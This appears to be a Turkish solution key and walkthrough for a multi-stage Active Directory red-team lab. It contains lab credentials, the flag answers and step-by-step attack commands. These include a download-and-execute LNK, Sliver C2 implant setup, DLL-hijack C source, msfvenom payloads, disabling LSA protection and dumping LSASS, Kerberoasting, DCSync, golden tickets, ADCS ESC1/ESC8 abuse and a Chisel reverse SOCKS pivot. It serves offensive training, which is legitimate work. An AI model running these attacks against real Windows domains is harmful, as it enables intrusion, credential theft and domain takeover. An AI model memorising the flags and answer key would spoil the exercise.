# CRTeamer Advanced Lab — Çözüm Anahtarı ve Walkthrough

| | |
|---|---|
| **Tarih** | 1 Ocak 2027 |
| **Amaç** | Sertifika sınavından daha zor, çok aşamalı lab; takıldığında başvurulacak çözüm notları |
| **Ana rapor** | `04-advanced-lab-kurulumu.md` |
| **Final snapshot** | Kali `advanced-lab-v4` (`22ab05af`), WinServer25 `advanced-lab-v3` (`6e26f5b6`), Win11 `advanced-lab-v5` (`0f59e82f`) |

> Not: `[DOĞRULANDI]` etiketli adımlar bu lab kurulumunda bizzat test edildi. Etiketsiz ileri adımlar standart yöntemlerdir; takıldığın noktada bana sorabilirsin.

---

## 0. Lab Özeti

### Ağlar
| Ağ | Subnet | Not |
|---|---|---|
| `NAT1` (VirtualBox NAT Network) | `10.0.2.0/24` | Kali `.3`, WinServer25 `.4`, Win11 `.5` |
| `LAB-INT` (VirtualBox intnet) | `10.10.0.0/24` | WinServer25 `.4`, Win11 `.5`; Kali'nin rotası yok |

### Makineler
| VM | Hostname | NAT1 IP | LAB-INT IP | Rol |
|---|---|---|---|---|
| `Kali` | `kali` | `10.0.2.3` | — | Saldırgan, C2, redirector, staging |
| `WinServer25` | `WIN-AHEKOF54CB1.lab.local` | `10.0.2.4` | `10.10.0.4` | DC, DNS, ADCS, JEA, IIS InternalMgmt |
| `Win11` | `WIN11.lab.local` | `10.0.2.5` | `10.10.0.5` | Domain client, dual-homed pivot, SRP |

### Kimlik bilgileri
| Hesap | Parola | Not |
|---|---|---|
| `LAB\Administrator` | `Password123!` | Domain Admin |
| `LAB\test.user` | `Password123!` | Assumed-breach başlangıç kullanıcısı |
| `LAB\sec.user` | `Password123!` | Düşük yetkili ikinci kullanıcı |
| `WIN11\vboxuser` | `Vboxuser2026!` | Win11 yerel admin |
| `LAB\svc_sql` | `Summer2026!` | SPN `MSSQLSvc/WIN-AHEKOF54CB1.lab.local:1433`; DCSync |
| `LAB\svc_legacy` | `Legacy2026!` | AS-REP roastable |
| `LAB\helpdesk` | `Str0ng!Pass2026` | `test.user` GenericAll; `svc_sql` ve `WIN11$` üzerinde yetkiler |
| `LAB\svc_web` | `Web2026!` | SPN `HTTP/portal.lab.local`, `HTTP/intranet.lab.local` |
| `LAB\svc_krb` | `Krb2026!` | SPN `HTTP/svc-krb.lab.local`; constrained delegation → `cifs/http/host WIN11.lab.local` |
| `WS02$` | `Wsq2026!` | RBCD saldırgan bilgisayar hesabı |
| `LAB\krbtgt` | — | DCSync sonrası hash alınabilir |

### Flag'ler (cevaplar)
| Flag | Konum | Erişim için gerekli |
|---|---|---|
| `FLAG{foothold_test_user_1a2b}` | Win11 `C:\Users\Public\Documents\flags\flag1_foothold.txt` | `test.user` oturumu |
| `FLAG{local_system_via_win11_privesc_7c4e}` | Win11 `C:\Windows\System32\config\flag_system.txt` | SYSTEM/Administrator |
| `FLAG{domain_admin_dcsync_3b9a}` | WinServer `C:\Users\Administrator\Desktop\flag_da.txt` | Domain Admin / DC erişimi |
| `FLAG{internal_segment_pivot_5f2d}` | `http://10.10.0.4:8080/secret.txt` | Win11 üzerinden pivot/SOCKS |

---

## 1. Başlangıç: Foothold ve Local Enumeration

Win11'de `LAB\test.user` / `Password123!` oturumu (veya WinRM/GuestControl) varsayılır.

```powershell
whoami /all
hostname
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"Domain"
ipconfig /all
net user
net localgroup administrators
net localgroup "Remote Desktop Users"
Get-Service | Where-Object {$_.Status -eq 'Running'} | Select Name,DisplayName
Get-ScheduledTask | Where-Object {$_.TaskPath -notmatch 'Microsoft'} | Select TaskName,State
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Safer\CodeIdentifiers'
Get-MpComputerStatus | Select RealTimeProtectionEnabled,BehaviorMonitorEnabled,AntivirusEnabled
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' | Select RunAsPPL
Get-Content 'C:\Users\Public\Documents\flags\flag1_foothold.txt'
```

- SRP: `DefaultLevel=0`, `PolicyScope=0`, `TransparentEnabled=1` → varsayılan Disallow, allowlist `%WINDIR%`, `%PROGRAMFILES%`, `C:\Program Files (x86)`.
- Defender real-time protection açık. `RunAsPPL=2` (LSA Protection) açık.
- Win11 iki NIC'lidir: `10.0.2.5` (NAT1) ve `10.10.0.5` (`LAB-INT`).

---

## 2. Initial Access Vektörleri

LabShare: `\\10.0.2.4\LabShare` (test.user Change, sec.user Read).

### 2.1 HTA
`\\10.0.2.4\LabShare\Onboarding\Onboarding_Form.hta` — benign marker: submit edilince `C:\Users\Public\hta_executed.txt` yazar.
```cmd
mshta \\10.0.2.4\LabShare\Onboarding\Onboarding_Form.hta
```
Not: SRP/Defender HTA'yı engelleyebilir; engellenirse HTA/LNK/SRIP bypass teknikleri (syllabus 12) devreye girer. HTA'nın doğrudan tıklama testi kurulumda yapılmadı.

### 2.2 LNK
`\\10.0.2.4\LabShare\Onboarding\Invoice_Q1_2027.lnk` → `powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "iwr -UseBasicParsing http://files.lab.local/lnk-test.ps1 | iex"`.
- `files.lab.local/lnk-test.ps1` çalışınca `C:\Users\Public\lnk_executed.txt` yazar.
- Gerçek saldırıda `lnk-test.ps1` içeriği Sliver stager/payload ile değiştirilir.

### 2.3 Sliver C2 ve Redirector `[DOĞRULANDI]`
- Kali'de `sliver.service` aktif; HTTPS listener `127.0.0.1:8443`, domain `c2.lab.local`.
- Nginx SNI redirector: `c2.lab.local:443` → `127.0.0.1:8443`.
- İmplant üretimi:
  ```text
  [127.0.0.1] sliver > generate --http c2.lab.local:443 --os windows --arch amd64 --save /tmp/sliver_test.exe
  ```
  (Sliver v1.7.9'da eski `--https` yok; `--http` kullanılır. Derleme ~3-4 dk sürdü.)
- Win11'de çalıştırılınca Sliver `implants` listesinde `TYPICAL_WORM` oturumu açıldı (`c2.lab.local:443` → Nginx → 8443).
- Örnek implant: `/opt/crteamer/www/files/sliver_test.exe`.
- Listener yeniden gerekirse:
  ```bash
  tmux new -s sliver-console
  sliver --config ~/.sliver-client/configs/ybserin_127.0.0.1.cfg console
  # console:
  https --lhost 127.0.0.1 --lport 8443 --domain c2.lab.local
  ```

---

## 3. Win11 Privilege Escalation

Win11'de birden fazla bağımsız yol var:

### 3.1 `VulnDllTask` — SYSTEM DLL Hijack `[DOĞRULANDI]`
- `C:\Program Files\VulnDll\app.exe` SYSTEM göreviyle 5 dk'da bir çalışır; `WorkingDirectory = C:\ProgramData\VulnDll`; `app.exe` `LoadLibrary("helper.dll")` çağırır.
- `C:\ProgramData\VulnDll` `test.user` tarafından yazılabilir.
- Native DLL derle:
  ```bash
  # Kali (mingw var) veya kendi derleyicin
  cat > helper.c <<'EOF'
  #include <windows.h>
  #include <string.h>
  BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID x) {
      if (r == DLL_PROCESS_ATTACH) {
          HANDLE f = CreateFileA("C:\\Users\\Public\\dll_executed.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
          if (f != INVALID_HANDLE_VALUE) { const char *m="DLL loaded\r\n"; DWORD w; WriteFile(f,m,(DWORD)strlen(m),&w,NULL); CloseHandle(f); }
      }
      return TRUE;
  }
  EOF
  x86_64-w64-mingw32-gcc -shared -O2 -o helper.dll helper.c
  ```
  Hazır örnek: `/opt/crteamer/www/files/helper_test.dll`.
- Win11'de `helper.dll` olarak `C:\ProgramData\VulnDll\helper.dll` konur; görevi bekle (≤5 dk) veya admin isen `Start-ScheduledTask VulnDllTask`.
- Doğrulama: `C:\Users\Public\dll_executed.txt` sahibi **`NT AUTHORITY\SYSTEM`** oldu.
- Gerçek payload için DLL içine flag kopyalama / admin ekleme / Sliver shellcode yazılabilir; örn. `helper.dll` DllMain içinde `CopyFileA("C:\\Windows\\System32\\config\\flag_system.txt", ...)` veya `WinExec("cmd /c net localgroup administrators LAB\\test.user /add", SW_HIDE)`.

### 3.2 `VulnBackupTask` — SYSTEM Scheduled Task `[DOĞRULANDI]`
- `C:\ProgramData\VulnTask\run.ps1` test.user yazabilir; görev SYSTEM olarak 5 dk'da bir çalışır.
- `marker.txt` ile görevin çalıştığı doğrulandı.
- Çözüm: `run.ps1` içeriğini örn.
  ```powershell
  Copy-Item 'C:\Windows\System32\config\flag_system.txt' 'C:\Users\Public\flag_system_out.txt' -Force
  # veya: net localgroup administrators LAB\test.user /add
  ```
  ile değiştir; 5 dk bekle; `flag_system_out.txt`'yi oku (veya admin olarak yeni oturum).

### 3.3 `VulnSvc` — SYSTEM Service + Weak ACL
- `C:\ProgramData\VulnSvc\svc.exe` test.user tarafından değiştirilebilir; servis `LocalSystem`, `DEMAND_START`, servis DACL'i `Authenticated Users` tam yetkili.
- Payload exe'yi `svc.exe` üzerine yaz; `sc start VulnSvc` (payload servis protokolü implement etmiyorsa SCM 1053 döndürür ama exe çalışır; `Start-Process sc.exe -ArgumentList 'start','VulnSvc'` kullan).
- Payload örneği: `msfvenom -p windows/x64/exec CMD='cmd /c copy C:\Windows\System32\config\flag_system.txt C:\Users\Public\f.txt' -f exe -o svc.exe` (Defender imza kontrolüne dikkat).

### 3.4 `VulnImpSvc` — LocalService + SeImpersonate `[DOĞRULANDI]`
- `C:\ProgramData\VulnImpSvc\svc.exe`, `NT AUTHORITY\LocalService`, test.user yazabilir; servis DACL AU tam yetkili.
- Payload servis olarak çalıştırıldı; `nt authority\local service` ve `SeImpersonatePrivilege Enabled` doğrulandı.
- LocalService→SYSTEM için PrintSpoofer/GodPotato gerekir; **PrintSpoofer64 Defender imzasına takıldı** (exe bloklandı). Çözüm: tool obfuscation/modifikasyon (syllabus 14) veya alternatif SeImpersonate exploit (kendi derlediğin / imzasız custom C).
- Örnek payload: `svc_imp.exe` (`advanced-setup/payloads/svc_imp.c`) — LocalService `whoami` ve PrintSpoofer denemesi yapar.

### 3.5 `WeakConfigSvc` — Weak Service DACL
- `LocalSystem`, `DEMAND_START`, servis DACL AU tam yetkili; `C:\ProgramData\WeakSvc\svc.exe`.
- Beklenen akış (`test.user` olarak):
  ```cmd
  sc.exe config WeakConfigSvc binPath= "C:\Temp\payload.exe"
  sc.exe start WeakConfigSvc
  ```
  (Kurulumda test.user ile uçtan uca çalıştırılmadı; DACL `sc sdshow` ile doğrulandı.)

### 3.6 `VulnUnquoted` — Unquoted Service Path
- ImagePath: `C:\VulnApp\legit svc.exe` (tırnaksız); `C:\VulnApp` test.user yazabilir; servis LocalSystem, demand, AU tam yetkili.
- Beklenen akış: `C:\VulnApp\legit.exe` oluştur (payload); `sc.exe start VulnUnquoted` → Windows `legit.exe`'yi çalıştırır.
  (Uçtan uca test edilmedi; yapılandırma ve ACL doğrulandı.)

### 3.7 `flag_system`
Yukarıdaki yollardan biriyle SYSTEM/Administrator olunca:
```powershell
Get-Content 'C:\Windows\System32\config\flag_system.txt'
# FLAG{local_system_via_win11_privesc_7c4e}
```

---

## 4. Credential Access & Replay

### 4.1 Registry hive dump (SYSTEM sonrası)
```powershell
reg save HKLM\SAM C:\Temp\SAM /y
reg save HKLM\SYSTEM C:\Temp\SYSTEM /y
reg save HKLM\SECURITY C:\Temp\SECURITY /y
```
Harici Unix makinesine (Kali) alıp:
```bash
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
# hashcat -m 1000 local_hashes.txt wordlist ; cache varsa DCC2 -> -m 2100
```
### 4.2 LSASS / Process Protection
- Win11'de `RunAsPPL=2`; `rundll32 comsvcs.dll MiniDump <lsass_pid>` erişim engellendi (doğrulandı).
- Standart dump için geçici olarak:
  ```powershell
  reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
  shutdown /r /t 0
  ```
  sonra `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <pid> C:\Temp\lsass.dmp full` veya Mimikatz `sekurlsa::minidump`.
- Alternatif: PPL bypass (imzalı sürücü istismarı vb.) — labın "process protection bypass" kısmı için ileri seviye.
### 4.3 DPAPI / Credential Manager
`test.user` oturumunda:
```powershell
cmdkey /list
vaultcmd /listcreds:"Windows Credentials" /all
```
Gerekirse `cmdkey /generic:lab.local /user:LAB\svc_web /pass:Web2026!` ile kendi test cred'ini ekleyip DPAPI pratiği yapabilirsin.

---

## 5. Active Directory Enumeration ve Yetki Zinciri

- LDAP signing zorunlu: **basit `ldapsearch` bind hata verir** (`Strong(er) authentication required`). `nxc`/`impacket`/LDAPS kullan.
```bash
nxc smb 10.0.2.4 -u test.user -p 'Password123!' -d LAB --shares --users --groups
nxc ldap 10.0.2.4 -u test.user -p 'Password123!' -d LAB --bloodhound --collection All --dns-server 10.0.2.4
# veya:
bloodhound-python -u test.user -p 'Password123!' -d lab.local -ns 10.0.2.4 -c All
impacket-GetADUsers lab.local/test.user:'Password123!' -all -dc-ip 10.0.2.4
```
- Win11'de `http://files.lab.local/SharpHound.exe` / `PowerView.ps1` indirilebilir; ancak SRP/Defender engeline dikkat.
- **ACL zinciri (PowerView / BloodHound ile görülür):**
  - `test.user` → `helpdesk` üzerinde **FULL CONTROL** (GenericAll)
  - `helpdesk` → `svc_sql` üzerinde **FULL CONTROL**
  - `helpdesk` → `WIN11$` üzerinde **GenericWrite / SPECIAL ACCESS** (RBCD)
  - `svc_sql` → Domain üzerinde **DCSync** (`Replicating Directory Changes`, `All`)
  - `svc_legacy` → `DoesNotRequirePreAuth=True` (AS-REP)
- ACL zinciri çözümü (kavramsal):
  1. `test.user` ile `helpdesk` parolasını resetle (`GenericAll` → `Set-ADAccountPassword`/PowerView `Set-DomainUserPassword`).
  2. `helpdesk` ile `svc_sql` parolasını resetle.
  3. `svc_sql` ile DCSync.

---

## 6. Domain Privilege Escalation / DCSync

### 6.1 Kerberoast → DCSync `[DOĞRULANDI]`
```bash
impacket-GetUserSPNs lab.local/test.user:'Password123!' -dc-ip 10.0.2.4 -request
# hashcat -m 13100 tgs.txt /opt/crteamer/wordlists/lab-passwords.txt --rules-file /usr/share/hashcat/rules/best64.rule
# sonuç: svc_sql: Summer2026!
```
DCSync:
```bash
impacket-secretsdump 'lab.local/svc_sql:Summer2026!@10.0.2.4' -just-dc-user Administrator
# testte: DCSYNC_OK, 32 karakterlik NT hash alındı
```
- Not: Kali'den DCSync hash'i ile `wmiexec` adımı testte timeout verdi. PTH/lateral için Win11 pivotu veya farklı araç (impacket-psexec, WinRM via proxy, golden ticket vb.) dene.
- `krbtgt` hash'i alınırsa Golden Ticket; makine hesabı hash'i ile Silver Ticket pratiği yapılabilir:
  ```bash
  impacket-ticketer -nthash <krbtgt_ntlm> -domain-sid S-1-5-21-513249649-3106246966-4068200812 -domain lab.local Administrator
  ```

### 6.2 AS-REP Roasting `[DOĞRULANDI]`
```bash
impacket-GetNPUsers lab.local/svc_legacy -no-pass -dc-ip 10.0.2.4 -request
# hashcat -m 18200 asrep.txt /opt/crteamer/wordlists/lab-passwords.txt
# sonuç: svc_legacy: Legacy2026!
```

### 6.3 Kerberoast diğer SPN'ler
`svc_web` (`Web2026!`) ve `svc_krb` (`Krb2026!`).

### 6.4 Constrained Delegation `[DOĞRULANDI]`
```bash
impacket-getST -spn cifs/WIN11.lab.local -impersonate Administrator -dc-ip 10.0.2.4 'lab.local/svc_krb:Krb2026!'
# Administrator@cifs_WIN11.lab.local@LAB.LOCAL.ccache
```

### 6.5 RBCD `[DOĞRULANDI]`
- `WIN11$` üzerinde `msDS-AllowedToActOnBehalfOfOtherIdentity` → `WS02$` (kurulumda admin ile set edildi; pratikte `helpdesk` GenericWrite ile yapılır).
- `impacket-rbcd` LDAP signing nedeniyle çalışmadı; Windows RSAT/PowerView/benzeri araçla (veya LDAPS ile) yaz:
  ```bash
  impacket-getST -spn cifs/WIN11.lab.local -impersonate Administrator -dc-ip 10.0.2.4 'lab.local/WS02$:Wsq2026!'
  ```
- Sonuç: Administrator ccache (test edildi).

---

## 7. ADCS (ESC1 / ESC15 / ESC8)

### 7.1 Keşif `[DOĞRULANDI]`
```bash
certipy-ad find -u test.user@lab.local -p 'Password123!' -dc-ip 10.0.2.4 -ldap-scheme ldap -vulnerable -stdout
```
- Varsayılan LDAPS bu ortamda SSL wrap hatası veriyor; `-ldap-scheme ldap` kullan.
- Bulgular: `User` şablonu **ESC1 + ESC15**, `Domain Users` enroll edebilir.
- CA: `LAB-CA`; Web Enrollment: `http://10.0.2.4/certsrv/` → **401 NTLM** (ESC8).

### 7.2 ESC1 Sertifika Talebi `[DOĞRULANDI]`
```bash
certipy-ad req -u test.user@lab.local -p 'Password123!' -ca LAB-CA -template User \
  -upn administrator@lab.local \
  -sid S-1-5-21-513249649-3106246966-4068200812-500 \
  -dc-ip 10.0.2.4 -ldap-scheme ldap
# administrator.pfx oluşur
```
- `-sid` olmadan alınan sertifika modern Windows SID eşleşmesi nedeniyle PKINIT'te reddedilir.
- `certipy auth -pfx administrator.pfx -dc-ip 10.0.2.4` testte TGT'yi aldı, ardından unPAC adımında `ciphertext integrity failure` verdi. Alternatif olarak Rubeus `asktgt /certificate:administrator.pfx` veya başka PKINIT aracı denenebilir.

### 7.3 ESC8 (HTTP Relay) Notları
- `/certsrv/` HTTP üzerinden NTLM auth'a açık (bilinçli olarak `sslFlags=None`).
- Relay için `ntlmrelayx.py` + bir tetikleyici (ör. `printerbug.py`, `PetitPotato`, `dfscoerce`) gerekir; uçtan uca relay testi henüz yapılmadı.
- Örnek:
  ```bash
  impacket-ntlmrelayx -t http://10.0.2.4/certsrv/certfnsh.asp -smb2support --adcs --template Machine
  ```

---

## 8. Lateral Movement & Pivot

- Kali → Win11: 135, 445, 3389, 5985 açık. `nxc winrm 10.0.2.5 -u Administrator -p 'Password123!' -d LAB -x whoami` → `Pwn3d!` `[DOĞRULANDI]`.
- Kali → DC 5985 **bloklu**; Win11 → DC WinRM açık `[DOĞRULANDI]`.
  - Win11 üzerinden: `Invoke-Command -ComputerName WIN-AHEKOF54CB1.lab.local -Credential (Get-Credential) -ScriptBlock { ... }`
  - Kali'den Win11'e `evil-winrm` ile girip pivot/araç upload edilebilir.
- **Chisel SOCKS pivot `[DOĞRULANDI]`:**
  ```bash
  # Kali
  chisel server --reverse --socks5 -p 8081
  # Win11 (chisel.exe: files.lab.local/chisel.exe)
  chisel.exe client 10.0.2.3:8081 R:socks
  # Kali
  curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.4:8080/secret.txt
  # FLAG{internal_segment_pivot_5f2d}
  ```
- Doğrudan `curl http://10.10.0.4:8080/secret.txt` Kali'den timeout verir; erişim yalnız pivot ile.
- **flag_da (DC):** `C:\Users\Administrator\Desktop\flag_da.txt` → `FLAG{domain_admin_dcsync_3b9a}` (DC'de Administrator/SYSTEM gerekir).

---

## 9. JEA ve Restricted Environment

- DC'de `JEA-Helpdesk` endpoint'i var; `test.user` bağlanabilir, `Remove-ADUser` reddedilir `[DOĞRULANDI]`.
```powershell
$cred = New-Object PSCredential('LAB\test.user',(ConvertTo-SecureString 'Password123!' -AsPlainText -Force))
$s = New-PSSession -ComputerName WIN-AHEKOF54CB1.lab.local -ConfigurationName JEA-Helpdesk -Credential $cred
Invoke-Command -Session $s -ScriptBlock { Get-ADUser test.user | Format-List Name,SamAccountName,Enabled }
Invoke-Command -Session $s -ScriptBlock { Remove-ADUser test.user -Confirm:$false }   # reddedilir
```
- Win11 Pro'da AppLocker yok; SRP + JEA kullanılıyor. PowerShell ScriptBlock logging + transcription aktif, log dizini `C:\PSLogs` (bypass pratiği için).

---

## 10. Persistence / Access Expansion (ileri seviye)

Bu adımlar önceden yapılandırılmadı; DA/DCSync sonrası serbest pratik:
- Altın/Bronz biletler (`impacket-ticketer`, Rubeus).
- AdminSDHolder/SDProp, SID History (`DSRestore`/Mimikatz).
- GPO ile startup script/scheduled task, WMI event subscription.
- DCShadow / DCSync ile gizli nesne değişiklikleri.
- ACL tabanlı kalıcılık: `helpdesk`/`svc_krb` gibi mevcut yollar zaten örnek.

---

## 11. Hızlı Sorun Giderme / Bilinen Tuzaklar

1. **Certipy LDAPS:** varsayılan çalışmıyor → `-ldap-scheme ldap` kullan.
2. **`ldapsearch`:** LDAP signing nedeniyle basit bind başarısız; `nxc`/impacket/LDAPS kullan.
3. **PrintSpoofer Defender:** exe çalıştırılmıyor ("virüslü/istenmeyen yazılım"); tool modifikasyonu/obfuscation veya alternatif SeImpersonate exploit gerekir.
4. **LSASS:** `RunAsPPL=2`; `comsvcs` dump erişim engellenir. `RunAsPPL=0` + reboot veya PPL bypass.
5. **WinRM boot:** Son durumda WinRM `AUTO_START` ve VulnSvc/VulnUnquoted `DEMAND_START`; boot sonrası 5985 açık. Snapshot geri dönerse sorun olursa `Start-Service WinRM`.
6. **`wmiexec` ile DC'ye PTH:** Kali'den denemede timeout oldu; Win11 pivotu/farklı lateral aracı kullan.
7. **Sliver generate:** v1.7.9'da `--http` kullan (eski `--https` yok); derleme 3-4 dk sürebilir.
8. **Chisel:** Kali'de `chisel server --reverse --socks5 -p 8081`; Win11'de `chisel.exe client 10.0.2.3:8081 R:socks`; SOCKS Kali'de `127.0.0.1:1080`.
9. **LNK/HTA:** `.hta` host'ta antivirüs tarafından silinebilir; lab içindeki LabShare kopyası güvenli.

---

## 12. Sınav Stili 5 Saatlik Pratik Senaryosu (öneri)

1. `test.user` ile Win11'de foothold; `flag1`.
2. Enumeration + Win11 privesc (`VulnDllTask` veya `VulnBackupTask`) → SYSTEM → `flag_system`.
3. Sam/Security/System dump + cached creds veya Win11'den DA session/DPAPI.
4. Kerberoast `svc_sql` → crack → DCSync; `svc_legacy` AS-REP; `svc_web`/`svc_krb`.
5. `svc_krb` constrained delegation → Win11; RBCD `WS02$` → Win11.
6. ADCS ESC1 request; ESC8 relay (opsiyonel).
7. Win11 pivot + Chisel SOCKS → iç segment `flag_internal`.
8. DC üzerinde `flag_da`.
9. Persistence ve temizlik notları.

Takıldığın adımda bu dosyadaki ilgili bölümü söyle; birlikte ilerleriz.
